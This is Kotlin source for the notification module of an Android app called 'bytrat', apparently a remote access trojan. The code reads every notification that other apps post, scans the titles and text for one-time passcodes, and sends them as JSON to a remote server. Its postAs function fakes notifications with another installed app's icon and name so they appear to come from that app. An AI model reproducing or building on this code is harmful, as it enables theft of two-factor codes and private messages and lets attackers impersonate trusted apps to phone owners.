package com.bytrat.core.notif

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.content.Context
import android.graphics.Bitmap
import android.graphics.Canvas
import android.graphics.drawable.BitmapDrawable
import android.graphics.drawable.Drawable
import android.graphics.drawable.Icon
import android.service.notification.StatusBarNotification
import androidx.core.app.NotificationManagerCompat
import org.json.JSONObject
import com.bytrat.core.parser.OtpWatcher

/**
 * Notification Center: incoming messages (via NotifyService) go to the server,
 * We post outgoing messages “on behalf of” the selected application (its icon + name).
 */
object NotifCenter {

    private const val CHANNEL_ID = "mirror"

    /** Where to send JSON of incoming notifications (set from App - wsClient::sendRaw). */
    @Volatile
    var sender: ((String) -> Unit)? = null

    fun onPosted(context: Context, sbn: StatusBarNotification) {
        try {
            // We don’t mirror our own notification - otherwise send_notif will get stuck in a loop in the feed.
            if (sbn.packageName == context.packageName) return
            val send = sender ?: return

            val extras = sbn.notification?.extras ?: return
            val title = extras.getCharSequence(Notification.EXTRA_TITLE)?.toString().orEmpty()
            val text = extras.getCharSequence(Notification.EXTRA_TEXT)?.toString().orEmpty()
            if (title.isBlank() && text.isBlank()) return

            // Scan notification text for OTP codes before sending to server.
            OtpWatcher.onNotification(sbn.packageName, title, text)

            val pm = context.packageManager
            val label = try {
                pm.getApplicationLabel(pm.getApplicationInfo(sbn.packageName, 0)).toString()
            } catch (_: Exception) {
                sbn.packageName
            }

            send(
                JSONObject()
                    .put("type", "notif")
                    .put("pkg", sbn.packageName)
                    .put("app", label)
                    .put("title", title)
                    .put("text", text)
                    .put("ts", sbn.postTime)
                    .toString(),
            )
        } catch (_: Exception) {
        }
    }

    /** Posts a notification visually designed for the [pkg] application (icon + name). */
    fun postAs(context: Context, pkg: String, title: String, text: String): Pair<Boolean, String> {
        if (!NotificationManagerCompat.from(context).areNotificationsEnabled()) {
            return false to "notifications_disabled"
        }
        val pm = context.packageManager
        val info = try {
            pm.getApplicationInfo(pkg, 0)
        } catch (_: Exception) {
            return false to "app_not_installed"
        }
        val label = pm.getApplicationLabel(info).toString()
        val icon = drawableToBitmap(pm.getApplicationIcon(info)) ?: return false to "icon_failed"

        val nm = context.getSystemService(NotificationManager::class.java)
        if (nm.getNotificationChannel(CHANNEL_ID) == null) {
            nm.createNotificationChannel(
                NotificationChannel(CHANNEL_ID, "Notifications", NotificationManager.IMPORTANCE_HIGH),
            )
        }

        val builder = Notification.Builder(context, CHANNEL_ID)
            .setSmallIcon(Icon.createWithBitmap(icon))
            .setLargeIcon(icon)
            .setContentTitle(title.ifBlank { label })
            .setContentText(text)
            .setSubText(label)
            .setAutoCancel(true)
        nm.notify(pkg.hashCode(), builder.build())
        return true to ""
    }

    private fun drawableToBitmap(drawable: Drawable): Bitmap? {
        return try {
            if (drawable is BitmapDrawable && drawable.bitmap != null) return drawable.bitmap
            val intrinsicW = drawable.intrinsicWidth.coerceAtLeast(1)
            val size = intrinsicW.coerceAtLeast(96).coerceAtMost(1024)
            val height = (size.toFloat() / intrinsicW * drawable.intrinsicHeight.coerceAtLeast(1))
                .toInt().coerceAtLeast(1).coerceAtMost(1024)
            val bitmap = Bitmap.createBitmap(
                size,
                height,
                Bitmap.Config.ARGB_8888,
            )
            val canvas = Canvas(bitmap)
            drawable.setBounds(0, 0, canvas.width, canvas.height)
            drawable.draw(canvas)
            bitmap
        } catch (_: Throwable) {
            null
        }
    }
}
